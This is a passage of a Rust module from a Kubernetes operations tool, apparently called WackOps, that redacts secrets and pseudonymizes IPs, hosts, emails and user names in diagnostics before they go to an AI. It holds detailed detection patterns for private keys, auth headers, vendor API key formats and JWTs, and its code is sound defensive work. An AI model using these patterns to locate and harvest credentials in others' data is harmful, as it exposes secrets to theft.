use chrono::Utc;
use directories::BaseDirs;
use regex::Regex;
use serde_json::Value;
use std::collections::{BTreeMap, HashMap, VecDeque};
use std::fs::{self, File, OpenOptions};
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::{LazyLock, Mutex};
use thiserror::Error;
use wackops_domain::{DiagnosticsReport, HiddenName, RedactionStats};
use zip::ZipWriter;
use zip::write::SimpleFileOptions;

const MAX_IN_MEMORY_LOGS: usize = 500;
const MAX_LOG_FILE_BYTES: u64 = 2 * 1024 * 1024;

#[derive(Debug, Error)]
pub enum DiagnosticsError {
    #[error("I/O error: {0}")]
    Io(#[from] std::io::Error),
    #[error("Zip export error: {0}")]
    Zip(#[from] zip::result::ZipError),
    #[error("Serialization error: {0}")]
    Json(#[from] serde_json::Error),
}

#[derive(Debug, Clone)]
pub struct RedactionOutcome<T> {
    pub sanitized: T,
    pub stats: RedactionStats,
}

#[derive(Debug, Clone, Default)]
pub struct RedactionOptions {
    pub scrub_network_and_pii: bool,
    pub extra_redacted_prefixes: Vec<String>,
    pub strip_k8s_metadata_bloat: bool,
}

/// Deterministic within-request pseudonymizer so the same internal IP/host/email
/// maps to the same placeholder across all attachments in a single AI request.
#[derive(Debug, Clone, Default)]
pub struct Pseudonymizer {
    /// For every kind of placeholder, the values and what stands for them.
    kinds: BTreeMap<&'static str, HashMap<String, String>>,
}

impl Pseudonymizer {
    pub fn new() -> Self {
        Self::default()
    }

    /// Goes on with the placeholders of an earlier request, so that they keep their meaning.
    pub fn continuing(names: &[HiddenName]) -> Self {
        let mut pseudo = Self::new();
        for name in names {
            let of_kind = |kind: &&str| name.placeholder.starts_with(&format!("[{kind}_"));
            if let Some(kind) = ["IP", "HOST", "EMAIL", "USER"].into_iter().find(of_kind) {
                let values = pseudo.kinds.entry(kind).or_default();
                values.insert(name.value.clone(), name.placeholder.clone());
            }
        }
        pseudo
    }

    /// What the placeholders stand for.
    pub fn hidden_names(&self) -> Vec<HiddenName> {
        let mut names: Vec<_> = self
            .kinds
            .values()
            .flatten()
            .map(|(value, placeholder)| HiddenName {
                placeholder: placeholder.clone(),
                value: value.clone(),
            })
            .collect();
        names.sort_by(|a, b| a.placeholder.cmp(&b.placeholder));
        names
    }

    fn map(&mut self, kind: &'static str, value: String) -> String {
        let values = self.kinds.entry(kind).or_default();
        let next = format!("[{kind}_{}]", values.len() + 1);
        values.entry(value).or_insert(next).clone()
    }
}

static PEM_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?s)(?:-----BEGIN [A-Z0-9 ]*PRIVATE KEY-----.*?-----END [A-Z0-9 ]*PRIVATE KEY-----|-----BEGIN PGP PRIVATE KEY BLOCK-----.*?-----END PGP PRIVATE KEY BLOCK-----|PuTTY-User-Key-File-[0-9]+:.*?(?:\r?\nPrivate-MAC:[^\r\n]*))",
    )
    .unwrap()
});

static AUTH_HEADER_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?im)\b(authorization|proxy-authorization|cookie|set-cookie|x-api-key|api-key|x-auth-token|x-vault-token|private-token|x-access-token)\s*:\s*([^\r\n]+)",
    )
    .unwrap()
});

// Allows empty username (e.g. redis://:pass@host:6379)
static URL_CREDS_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"([a-zA-Z][a-zA-Z0-9+.-]*://)([^/\s:@]*):([^/\s@]+)@").unwrap());

static URL_QUERY_SECRET_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)([?&](?:sig|signature|x-amz-signature|x-amz-security-token|x-amz-credential|access_token|id_token|refresh_token|api_key|apikey|token|password|passwd|secret|client_secret|auth)=)([^&\s"'<>#]+)"#,
    )
    .unwrap()
});

static SEMICOLON_CONN_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)\b(Password|Pwd|AccountKey|SharedAccessKey|AccessKey|SecretKey|UserPassword)\s*=\s*([^;\r\n"']+)"#,
    )
    .unwrap()
});

static JWT_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\beyJ[A-Za-z0-9_-]{8,}\.eyJ[A-Za-z0-9_-]{8,}\.[A-Za-z0-9_-]{8,}\b").unwrap()
});

static VENDOR_KEY_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\b(?:AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|AIza[0-9A-Za-z_-]{30,}|ya29\.[0-9A-Za-z_.-]{20,}|gh[pousr]_[A-Za-z0-9]{20,}|github_pat_[A-Za-z0-9_]{20,}|glpat-[A-Za-z0-9_-]{16,}|sk-(?:proj-|ant-|live-|test-)?[A-Za-z0-9_-]{20,}|sk_live_[A-Za-z0-9]{16,}|rk_live_[A-Za-z0-9]{16,}|hf_[A-Za-z0-9]{20,}|xox[baprs]-[A-Za-z0-9-]{10,}|xapp-[0-9]-[A-Za-z0-9-]+|tskey-(?:auth|api|client)-[A-Za-z0-9_-]{12,}|hv[sbr]\.[A-Za-z0-9_-]{16,}|npm_[A-Za-z0-9]{20,}|pypi-[A-Za-z0-9_-]{20,})\b",
    )
    .unwrap()
});

static DOCKER_AUTH_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)("auth"\s*:\s*")([^"\r\n]{8,})(")"#).unwrap());

static BEARER_INLINE_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"(?i)\bbearer\s+([A-Za-z0-9._\-~+/]+=*)").unwrap());

// Matches quoted values (including spaces) or unquoted values after sensitive keys
static KEY_VALUE_SECRET_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)(["']?(?:[A-Za-z0-9_.-]*(?:token|password|passwd|client-key-data|client-certificate-data|api[_-]?key|apikey|secret|private[_-]?key|client_secret|access_key|secret_key|signing_key|webhook_secret|auth_key|tls\.key))["']?\s*[:=]\s*)(?:"([^"\r\n]+)"|'([^'\r\n]+)'|([^\s,;'"\r\n\}\]]+))"#,
    )
    .unwrap()
});

// These also run on serialized JSON, so they must stop at quotes and escapes.
static WINDOWS_USER_PATH_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(?i)([A-Z]:[\\/]+Users[\\/]+)([^\\/\s"]+)"#).unwrap());

static UNIX_USER_PATH_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r#"(/(?:home|Users)/)([^\\/\s"]+)"#).unwrap());

static PRIVATE_IPV4_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\b(?:10\.(?:\d{1,3}\.){2}\d{1,3}|172\.(?:1[6-9]|2\d|3[01])\.\d{1,3}\.\d{1,3}|192\.168\.\d{1,3}\.\d{1,3}|100\.(?:6[4-9]|[7-9]\d|1[01]\d|12[0-7])\.\d{1,3}\.\d{1,3})\b",
    )
    .unwrap()
});

static PRIVATE_HOST_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"(?i)\b[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?(?:\.[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?)*\.(?:cluster\.local|svc|internal|local|ts\.net|lan|home\.arpa|corp)\b",
    )
    .unwrap()
});

static EMAIL_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}\b").unwrap()
});

static UUID_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$")
        .unwrap()
});

static CANDIDATE_TOKEN_RE: LazyLock<Regex> =
    LazyLock::new(|| Regex::new(r"[A-Za-z0-9+/=_-]{32,}").unwrap());

static SENSITIVE_YAML_BLOCK_KEY_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)^([ \t]*)["']?[A-Za-z0-9_.-]*(?:password|passwd|token|secret|private[_-]?key|api[_-]?key|client[_-]?key|tls\.key|auth)["']?\s*:\s*[|>][-+]?\s*(?:#.*)?$"#,
    )
    .unwrap()
});

const SENSITIVE_ENV_KEYWORDS: &[&str] = &[
    "SECRET",
    "TOKEN",
    "KEY",
    "PASS",
    "PWD",
    "CRED",
    "AUTH",
    "CERT",
    "DSN",
    "COOKIE",
    "JWT",
    "WEBHOOK",
    "PRIVATE",
    "CONN_STR",
    "CONNECTION_STRING",
];

const SENSITIVE_CLI_FLAGS: &[&str] = &[
    "--password",
    "--passwd",
    "--token",
    "--secret",
    "--api-key",
    "--apikey",
    "--auth",
    "--dsn",
    "--client-secret",
    "--private-key",
    "-p",
];

fn is_already_redacted(val: &str) -> bool {
    let t = val.trim();
    t.starts_with("[REDACTED") || t.starts_with("<BINARY_DATA_OMITTED")
}

static PLACEHOLDER_RE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r"\[(?:REDACTED[A-Z_]*|(?:IP|HOST|EMAIL|USER)_[0-9]+)\]|[\\/]\[USER\]|<(?:MASKED|BINARY_DATA_OMITTED)\b",
    )
    .unwrap()
});

/// Whether a text has something that WackOps puts in place of a hidden value.
pub fn has_placeholder(text: &str) -> bool {
    PLACEHOLDER_RE.is_match(text)
}

pub fn is_sensitive_name(name: &str) -> bool {
    let upper = name.to_ascii_uppercase();
    // Avoid false positives on harmless Kubernetes names like KEYCLOAK_HOST or TOKEN_TTL
    if upper.ends_with("_HOST")
        || upper.ends_with("_PORT")
        || upper.ends_with("_TTL")
        || upper.ends_with("_TIMEOUT")
        || upper.ends_with("_ENABLED")
        || upper.ends_with("_MODE")
        || upper.ends_with("_PATH")
        || upper.ends_with("_FILE")
        || upper.ends_with("_DIR")
        || upper.ends_with("_NAME")
        || upper.ends_with("_TYPE")
        || upper.ends_with("_ALGORITHM")
        || upper.ends_with("_HEADER")
    {
        return false;
    }
    SENSITIVE_ENV_KEYWORDS.iter().any(|kw| upper.contains(kw))
}

fn is_sensitive_json_key(lower: &str) -> bool {
    lower.contains("token")
        || lower.contains("password")
        || lower.contains("passwd")
        || lower.contains("secret")
        || lower.contains("private_key")
        || lower.contains("privatekey")
        || lower.contains("private-key")
        || lower.contains("apikey")
        || lower.contains("api_key")
        || lower.contains("api-key")
        || lower.contains("authorization")
        || lower.contains("client-key")
        || lower.contains("client-certificate")
        || lower == "auth"
}

fn redact_yaml_multiline_blocks(input: &str, stats: &mut RedactionStats) -> String {
    let lines: Vec<&str> = input.lines().collect();
    if lines.is_empty() {
        return input.to_string();
    }
    let mut out = Vec::with_capacity(lines.len());
    let mut i = 0;
    while i < lines.len() {
        let line = lines[i];
        if let Some(caps) = SENSITIVE_YAML_BLOCK_KEY_RE.captures(line) {
            let key_indent = caps.get(1).map(|m| m.as_str().len()).unwrap_or(0);
            out.push(line.to_string());
            let mut j = i + 1;
            let mut replaced_any = false;
            while j < lines.len() {
                let next = lines[j];
                if next.trim().is_empty() {
                    j += 1;
                    continue;
                }
                let next_indent = next.len() - next.trim_start_matches([' ', '\t']).len();
                if next_indent > key_indent {
                    replaced_any = true;
                    j += 1;
                } else {
                    break;
                }
            }
            if replaced_any {
                let indent = " ".repeat(key_indent + 2);
                out.push(format!("{indent}[REDACTED_BLOCK_SECRET]"));
                stats.env_values += 1;
                i = j;
                continue;
            }
        }
        out.push(line.to_string());
        i += 1;
    }
    let mut joined = out.join("\n");
    if input.ends_with('\n') && !joined.ends_with('\n') {
        joined.push('\n');
    }
    joined
}

fn shannon_entropy(s: &str) -> f64 {
    let mut counts = [0usize; 128];
    let mut total = 0usize;
    for b in s.bytes() {
        if (b as usize) < 128 {
            counts[b as usize] += 1;
            total += 1;
        }
    }
    if total == 0 {
        return 0.0;
    }
    let total_f = total as f64;
    let mut entropy = 0.0;
    for c in counts {
        if c > 0 {
            let p = c as f64 / total_f;
            entropy -= p * p.log2();
        }
    }
    entropy
}

/// `Pod/api-5d9f7c-x2kqp`, `shop/api-5d9f7c-x2kqp`, `Pod/shop/api-5d9f7c-x2kqp`, or a Pod in events of
/// the kubelet: `api-5d9f7c-x2kqp_shop`. A word of a name is short, so a random text between the
/// slashes does not pass. Base64 has no `-`, and its variant for URLs has no `/`.
fn is_resource_path(token: &str) -> bool {
    const LONGEST_WORD: usize = 20;
    const LONGEST_KIND: usize = 40;
    let is_kind = |part: &str| {
        (1..=LONGEST_KIND).contains(&part.len())
            && part.bytes().all(|b| b.is_ascii_alphabetic())
            && (part.as_bytes()[0].is_ascii_uppercase()
                || part.bytes().all(|b| b.is_ascii_lowercase()))
    };
    // Paths of webhooks often have a bare UUID, and names do not
    let is_name = |part: &str| {
        !part.is_empty()
            && !UUID_RE.is_match(part)
            && part.split('-').all(|word| {
                word.len() <= LONGEST_WORD
                    && word
                        .bytes()
                        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit())
            })
    };
    if !token.contains('-') {
        return false;
    }
    if let Some((name, namespace)) = token.split_once('_') {
        return is_name(name) && is_name(namespace);
    }
    let (first, rest) = token.split_once('/').unwrap_or(("", token));
    (is_kind(first) || is_name(first)) && rest.split('/').all(is_name)
}

/// The address of a webhook can be a secret, even if it reads like names. A text without spaces that
/// is too long to search counts as one.
fn is_in_url(text: &str, start: usize) -> bool {
    const LONGEST_URL: usize = 2048;
    let mut from = start.saturating_sub(LONGEST_URL);
    while !text.is_char_boundary(from) {
        from += 1;
    }
    let before = &text[from..start];
    match before.rfind(|c: char| c.is_whitespace() || "\"'<>`".contains(c)) {
        Some(at) => before[at..].contains("://"),
        None => from > 0 || before.contains("://"),
    }
}

fn is_high_entropy_secret_candidate(token: &str, full_text: &str, start: usize) -> bool {
    if token.len() < 32 || is_already_redacted(token) || UUID_RE.is_match(token) {
        return false;
    }
    // Preserve sha256:/sha512: image and layer digests (UTF-8 char-boundary safe)
    let mut prefix_start = start.saturating_sub(12);
    while prefix_start < start && !full_text.is_char_boundary(prefix_start) {
        prefix_start += 1;
    }
    let prefix_window = &full_text[prefix_start..start];
    let lower_prefix = prefix_window.to_ascii_lowercase();
    if lower_prefix.ends_with("sha256:")
        || lower_prefix.ends_with("sha512:")
        || lower_prefix.ends_with("digest:")
        || lower_prefix.ends_with("sha256=")
    {
        return false;
    }
    // Skip obvious Kubernetes resource names (all lowercase + digits + hyphens, no uppercase or base64 symbols)
    if token
        .bytes()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
        && token.contains('-')
    {
        return false;
    }
    if is_resource_path(token) && !is_in_url(full_text, start) {
        return false;
    }
    // Skip pure uppercase identifiers with underscores (e.g. LONG_ENVIRONMENT_VARIABLE_CONSTANT_NAME)
    if token
        .bytes()
        .all(|b| b.is_ascii_uppercase() || b.is_ascii_digit() || b == b'_')
        && token.contains('_')
    {
        return false;
    }
    // Skip pure hex of length 64 when preceded by `@` or `/` (digest or git commit)
    let is_pure_hex = token.bytes().all(|b| b.is_ascii_hexdigit());
    if is_pure_hex
        && (token.len() == 40 || token.len() == 64)
        && (lower_prefix.ends_with('@')
            || lower_prefix.ends_with('/')
            || lower_prefix.ends_with(':'))
    {
        return false;
    }

    let has_upper = token.bytes().any(|b| b.is_ascii_uppercase());
    let has_lower = token.bytes().any(|b| b.is_ascii_lowercase());
    let has_digit = token.bytes().any(|b| b.is_ascii_digit());
    let has_sym = token.bytes().any(|b| matches!(b, b'+' | b'/' | b'=' | b'_' | b'-'));
    let classes =
        usize::from(has_upper) + usize::from(has_lower) + usize::from(has_digit) + usize::from(has_sym);

    let entropy = shannon_entropy(token);
    if is_pure_hex {
        token.len() >= 40 && entropy >= 3.5 && (has_digit && (has_lower || has_upper))
    } else {
        classes >= 3 && entropy >= 4.0
    }
}

fn redact_high_entropy(input: &str, stats: &mut RedactionStats) -> String {
    let mut out = String::with_capacity(input.len());
    let mut last = 0usize;
    for m in CANDIDATE_TOKEN_RE.find_iter(input) {
        let tok = m.as_str();
        if is_high_entropy_secret_candidate(tok, input, m.start()) {
            out.push_str(&input[last..m.start()]);
            out.push_str("[REDACTED_HIGH_ENTROPY]");
            stats.high_entropy += 1;
            last = m.end();
        }
    }
    if last == 0 {
        input.to_string()
    } else {
        out.push_str(&input[last..]);
        out
    }
}

fn redact_extra_prefixes(
    input: &str,
    prefixes: &[String],
    stats: &mut RedactionStats,
) -> String {
    let mut current = input.to_string();
    for prefix in prefixes {
        let trimmed = prefix.trim();
        if trimmed.len() < 3 {
            continue;
        }
        let pattern = format!(r"{}[A-Za-z0-9._\-~+/=]{{6,}}", regex::escape(trimmed));
        if let Ok(re) = Regex::new(&pattern) {
            let mut count = 0usize;
            current = re
                .replace_all(&current, |_: &regex::Captures<'_>| {
                    count += 1;
                    "[REDACTED_VENDOR_KEY]"
                })
                .into_owned();
            stats.vendor_keys += count;
        }
    }
    current
}

/// Hides only what can be a name. Everything else stays visible to the AI: a log line could put a
/// shell command here, which would come back in a suggested command.
fn hide_user_names(input: &str, pseudo: &mut Pseudonymizer) -> String {
    let mut out = input.to_string();
    for path in [&WINDOWS_USER_PATH_RE, &UNIX_USER_PATH_RE] {
        out = path
            .replace_all(&out, |caps: &regex::Captures<'_>| {
                let end = caps[2].find(|c: char| !c.is_alphanumeric() && !"._-".contains(c));
                let name = caps[2][..end.unwrap_or(caps[2].len())].trim_end_matches('.');
                if name.is_empty() {
                    return caps[0].to_string();
                }
                let placeholder = pseudo.map("USER", name.to_string());
                format!("{}{placeholder}{}", &caps[1], &caps[2][name.len()..])
            })
            .into_owned();
    }
    out
}

/// The profile of the user who runs WackOps can be somewhere else than in `Users`.
fn scrub_own_profile_path(input: &str) -> String {
    let mut out = input.to_string();
    if let Ok(profile) = std::env::var("USERPROFILE")
        && !profile.is_empty()
    {
        out = out.replace(&profile, r"C:\Users\[USER]");
        let slash = profile.replace('\\', "/");
        out = out.replace(&slash, "C:/Users/[USER]");
    }
    out
}

pub fn scrub_user_profile_paths(input: &str) -> String {
    let mut out = scrub_own_profile_path(input);
    out = WINDOWS_USER_PATH_RE
        .replace_all(&out, "${1}[USER]")
        .into_owned();
    out = UNIX_USER_PATH_RE
        .replace_all(&out, "${1}[USER]")
        .into_owned();
    out
}

pub fn redact_text_with_stats(
    input: &str,
    opts: &RedactionOptions,
    pseudo: &mut Pseudonymizer,
) -> RedactionOutcome<String> {
    let mut stats = RedactionStats::default();

    // 1. Private key blocks (PEM, PGP, PuTTY)
    let mut pem_count = 0usize;
    let s = PEM_RE
        .replace_all(input, |_: &regex::Captures<'_>| {
            pem_count += 1;
            "[REDACTED_PRIVATE_KEY]"
        })
        .into_owned();
    stats.pem_blocks += pem_count;

    // 2. YAML multiline block scalars for sensitive keys
    let s = redact_yaml_multiline_blocks(&s, &mut stats);

    // 3. HTTP auth / cookie / API key headers
    let mut hdr_count = 0usize;
    let s = AUTH_HEADER_RE
        .replace_all(&s, |caps: &regex::Captures<'_>| {
            let val = caps.get(2).map(|m| m.as_str()).unwrap_or("");
            if is_already_redacted(val) {
                return caps.get(0).unwrap().as_str().to_string();
            }
            hdr_count += 1;
            format!("{}: [REDACTED]", &caps[1])
        })
        .into_owned();
    stats.headers += hdr_count;

    // 4. URL credentials (including empty username like redis://:pass@host)
    let mut url_count = 0usize;
    let s = URL_CREDS_RE
        .replace_all(&s, |caps: &regex::Captures<'_>| {
            if caps[3].starts_with("[REDACTED") {
                return caps.get(0).unwrap().as_str().to_string();
            }
            url_count += 1;
            if caps[2].is_empty() {
                format!("{}:[REDACTED_PASS]@", &caps[1])
            } else {
                format!("{}[REDACTED_USER]:[REDACTED_PASS]@", &caps[1])
            }
        })
        .into_owned();

    // 5. URL query-string secrets
    let s = URL_QUERY_SECRET_RE
        .replace_all(&s, |caps: &regex::Captures<'_>| {
            if is_already_redacted(&caps[2]) {
                return caps.get(0).unwrap().as_str().to_string();
            }
            url_count += 1;
            format!("{}[REDACTED]", &caps[1])
        })
        .into_owned();

    // 6. Semicolon connection strings
    let s = SEMICOLON_CONN_RE
        .replace_all(&s, |caps: &regex::Captures<'_>| {
            if is_already_redacted(&caps[2]) {
                return caps.get(0).unwrap().as_str().to_string();
            }
            url_count += 1;
            format!("{}=[REDACTED]", &caps[1])
        })
        .into_owned();
    stats.url_creds += url_count;

    // 7. Standalone 3-segment JWTs
    let mut jwt_count = 0usize;
    let s = JWT_RE
        .replace_all(&s, |_: &regex::Captures<'_>| {
            jwt_count += 1;
            "[REDACTED_JWT]"
        })
        .into_owned();
    stats.jwts += jwt_count;

    // 8. High-confidence vendor prefixes + user custom prefixes
    let mut vendor_count = 0usize;
    let s = VENDOR_KEY_RE
        .replace_all(&s, |_: &regex::Captures<'_>| {
            vendor_count += 1;
            "[REDACTED_VENDOR_KEY]"
        })
        .into_owned();
    stats.vendor_keys += vendor_count;
    let s = redact_extra_prefixes(&s, &opts.extra_redacted_prefixes, &mut stats);

    // 9. .dockerconfigjson "auth" values
    let mut docker_count = 0usize;
    let s = DOCKER_AUTH_RE
        .replace_all(&s, |caps: &regex::Captures<'_>| {
            if is_already_redacted(&caps[2]) {
                return caps.get(0).unwrap().as_str().to_string();
            }
            docker_count += 1;
            format!("{}[REDACTED]{}", &caps[1], &caps[3])
        })
        .into_owned();
    stats.vendor_keys += docker_count;

    // 10. Inline Bearer tokens
    let mut kv_count = 0usize;
    let s = BEARER_INLINE_RE
        .replace_all(&s, |caps: &regex::Captures<'_>| {
            if is_already_redacted(&caps[1]) {
                return caps.get(0).unwrap().as_str().to_string();
            }
            kv_count += 1;
            "Bearer [REDACTED]".to_string()
        })
        .into_owned();

    // 11. Sensitive key=value / key: value (including quoted values with spaces)
    let s = KEY_VALUE_SECRET_RE
        .replace_all(&s, |caps: &regex::Captures<'_>| {
            let val = caps
                .get(2)
                .or_else(|| caps.get(3))
                .or_else(|| caps.get(4))
                .map(|m| m.as_str())
                .unwrap_or("");
            if is_already_redacted(val) || val == "null" || val == "true" || val == "false" {
                return caps.get(0).unwrap().as_str().to_string();
            }
            kv_count += 1;
            format!("{}[REDACTED_CREDENTIAL]", &caps[1])
        })
        .into_owned();
    stats.env_values += kv_count;

    // 12. High-entropy opaque tokens
    let mut s = redact_high_entropy(&s, &mut stats);

    // 13. Optional deterministic network/PII pseudonymizer
    if opts.scrub_network_and_pii {
        let before_paths = s.clone();
        s = scrub_own_profile_path(&hide_user_names(&s, pseudo));
        if s != before_paths {
            stats.ips_hosts_pii += 1;
        }
        let mut pii_count = 0usize;
        s = EMAIL_RE
            .replace_all(&s, |caps: &regex::Captures<'_>| {
                pii_count += 1;
                pseudo.map("EMAIL", caps[0].to_ascii_lowercase())
            })
            .into_owned();
        s = PRIVATE_IPV4_RE
            .replace_all(&s, |caps: &regex::Captures<'_>| {
                pii_count += 1;
                pseudo.map("IP", caps[0].to_string())
            })
            .into_owned();
        s = PRIVATE_HOST_RE
            .replace_all(&s, |caps: &regex::Captures<'_>| {
                pii_count += 1;
                pseudo.map("HOST", caps[0].to_ascii_lowercase())
            })
            .into_owned();
        stats.ips_hosts_pii += pii_count;
    }

    RedactionOutcome {
        sanitized: s,
        stats,
    }
}

pub fn redact_text(input: &str) -> String {
    let mut pseudo = Pseudonymizer::new();
    redact_text_with_stats(input, &RedactionOptions::default(), &mut pseudo).sanitized
}

fn redact_command_or_args_array(
    items: &[Value],
    opts: &RedactionOptions,
    pseudo: &mut Pseudonymizer,
    stats: &mut RedactionStats,
) -> Value {
    let mut out = Vec::with_capacity(items.len());
    let mut redact_next = false;
    for item in items {
        if let Some(s) = item.as_str() {
            if redact_next {
                out.push(Value::String("[REDACTED_ARG]".to_string()));
                stats.env_values += 1;
                redact_next = false;
                continue;
            }
            let lower = s.to_ascii_lowercase();
            // Check --flag=value form
            if let Some((flag, val)) = s.split_once('=') {
                let flag_lower = flag.to_ascii_lowercase();
                if SENSITIVE_CLI_FLAGS.iter().any(|f| flag_lower == *f) && !val.is_empty() {
                    out.push(Value::String(format!("{flag}=[REDACTED_ARG]")));
                    stats.env_values += 1;
                    continue;
                }
            }
            // Check standalone sensitive flag preceding value
            if SENSITIVE_CLI_FLAGS.iter().any(|f| lower == *f) {
                out.push(Value::String(s.to_string()));
                redact_next = true;
                continue;
            }
            let res = redact_text_with_stats(s, opts, pseudo);
            stats.merge(&res.stats);
            out.push(Value::String(res.sanitized));
        } else {
            redact_next = false;
            out.push(redact_json_inner(item, false, false, opts, pseudo, stats));
        }
    }
    Value::Array(out)
}

fn redact_configmap_string_value(
    val: &str,
    opts: &RedactionOptions,
    pseudo: &mut Pseudonymizer,
    stats: &mut RedactionStats,
) -> String {
    // Line-oriented KEY=VALUE / key: value scrubbing for .env/.properties/YAML blobs inside ConfigMaps
    let mut lines = Vec::new();
    for line in val.lines() {
        let trimmed = line.trim();
        if let Some((k, v)) = trimmed.split_once('=')
            && !k.contains(' ')
            && is_sensitive_name(k.trim())
            && !v.trim().is_empty()
            && !is_already_redacted(v)
        {
            let indent = &line[..line.len() - line.trim_start().len()];
            lines.push(format!("{indent}{}=[REDACTED_ENV_VALUE]", k.trim()));
            stats.env_values += 1;
            continue;
        }
        if let Some((k, v)) = trimmed.split_once(':')
            && !k.contains(' ')
            && is_sensitive_name(k.trim())
            && !v.trim().is_empty()
            && !v.trim().starts_with('|')
            && !v.trim().starts_with('>')
            && !is_already_redacted(v)
        {
            let indent = &line[..line.len() - line.trim_start().len()];
            lines.push(format!("{indent}{}: [REDACTED_ENV_VALUE]", k.trim()));
            stats.env_values += 1;
            continue;
        }
        lines.push(line.to_string());
    }
    let pre = lines.join("\n");
    let res = redact_text_with_stats(&pre, opts, pseudo);
    stats.merge(&res.stats);
    res.sanitized
}

fn redact_json_inner(
    value: &Value,
    in_secret: bool,
    in_configmap: bool,
    opts: &RedactionOptions,
    pseudo: &mut Pseudonymizer,
    stats: &mut RedactionStats,
) -> Value {
    match value {
        Value::Object(map) => {
            let kind_str = map.get("kind").and_then(Value::as_str).unwrap_or("");
            let is_secret_here = in_secret
                || kind_str.eq_ignore_ascii_case("Secret")
                || kind_str.eq_ignore_ascii_case("SecretList");
            let is_configmap_here = in_configmap || kind_str.eq_ignore_ascii_case("ConfigMap");

            // Kubernetes container env[] object: {"name": "<SENSITIVE>", "value": "..."}
            let is_sensitive_env_obj = map
                .get("name")
                .and_then(Value::as_str)
                .is_some_and(is_sensitive_name)
                && map.get("value").and_then(Value::as_str).is_some();

            // The metadata of an object in the cluster, or a reference to its owner
            let has_cluster_uid = map.contains_key("creationTimestamp")
                || ["apiVersion", "kind", "name"]
                    .iter()
                    .all(|key| map.contains_key(*key));

            let mut out = serde_json::Map::with_capacity(map.len());
            for (k, v) in map {
                let lower = k.to_ascii_lowercase();

                // Long fields and random IDs say nothing about the state
                let is_runtime_id = v.as_str().is_some_and(|id| match k.as_str() {
                    "uid" => has_cluster_uid,
                    "containerID" => id.contains("://"),
                    "machineID" | "systemUUID" | "bootID" => map.contains_key("kubeletVersion"),
                    _ => false,
                });
                if opts.strip_k8s_metadata_bloat
                    && (lower == "managedfields"
                        || lower == "kubectl.kubernetes.io/last-applied-configuration"
                        || is_runtime_id)
                {
                    stats.stripped_k8s_fields += 1;
                    continue;
                }

                // Always redact last-applied-configuration inside Secret resources (now recursively propagated!)
                if is_secret_here && lower == "kubectl.kubernetes.io/last-applied-configuration" {
                    stats.secrets_blocked += 1;
                    out.insert(k.clone(), Value::String("[REDACTED]".to_string()));
                    continue;
                }

                // ConfigMap binaryData omission
                if is_configmap_here && lower == "binarydata" {
                    if let Value::Object(bin_map) = v {
                        let mut omitted = serde_json::Map::new();
                        for (bk, bv) in bin_map {
                            let nbytes = bv.as_str().map(|s| s.len()).unwrap_or(0);
                            omitted.insert(
                                bk.clone(),
                                Value::String(format!("<BINARY_DATA_OMITTED: {nbytes} bytes>")),
                            );
                            stats.stripped_k8s_fields += 1;
                        }
                        out.insert(k.clone(), Value::Object(omitted));
                    } else {
                        stats.stripped_k8s_fields += 1;
                        out.insert(
                            k.clone(),
                            Value::String("<BINARY_DATA_OMITTED: 0 bytes>".to_string()),
                        );
                    }
                    continue;
                }

                // Sensitive container env[] value
                if is_sensitive_env_obj && lower == "value" {
                    stats.env_values += 1;
                    out.insert(k.clone(), Value::String("[REDACTED_ENV_VALUE]".to_string()));
                    continue;
                }

                // Container command/args sensitive CLI flags
                if (lower == "command" || lower == "args")
                    && let Value::Array(arr) = v
                {
                    out.insert(
                        k.clone(),
                        redact_command_or_args_array(arr, opts, pseudo, stats),
                    );
                    continue;
                }

                // Secret data / stringData or sensitive key names
                if (is_secret_here && (lower == "data" || lower == "stringdata"))
                    || is_sensitive_json_key(&lower)
                {
                    if let Value::Object(secret_map) = v {
                        let mut masked = serde_json::Map::new();
                        for (sk, _) in secret_map {
                            masked.insert(sk.clone(), Value::String("[REDACTED]".to_string()));
                            if is_secret_here {
                                stats.secrets_blocked += 1;
                            } else {
                                stats.env_values += 1;
                            }
                        }
                        out.insert(k.clone(), Value::Object(masked));
                    } else {
                        if is_secret_here {
                            stats.secrets_blocked += 1;
                        } else {
                            stats.env_values += 1;
                        }
                        out.insert(k.clone(), Value::String("[REDACTED]".to_string()));
                    }
                    continue;
                }

                // ConfigMap data map: scrub embedded .env / properties / YAML values
                if is_configmap_here
                    && lower == "data"
                    && let Value::Object(cm_map) = v
                {
                    let mut clean_cm = serde_json::Map::with_capacity(cm_map.len());
                    for (ck, cv) in cm_map {
                        if is_sensitive_name(ck) {
                            stats.env_values += 1;
                            clean_cm.insert(
                                ck.clone(),
                                Value::String("[REDACTED_ENV_VALUE]".to_string()),
                            );
                        } else if let Some(sv) = cv.as_str() {
                            clean_cm.insert(
                                ck.clone(),
                                Value::String(redact_configmap_string_value(
                                    sv, opts, pseudo, stats,
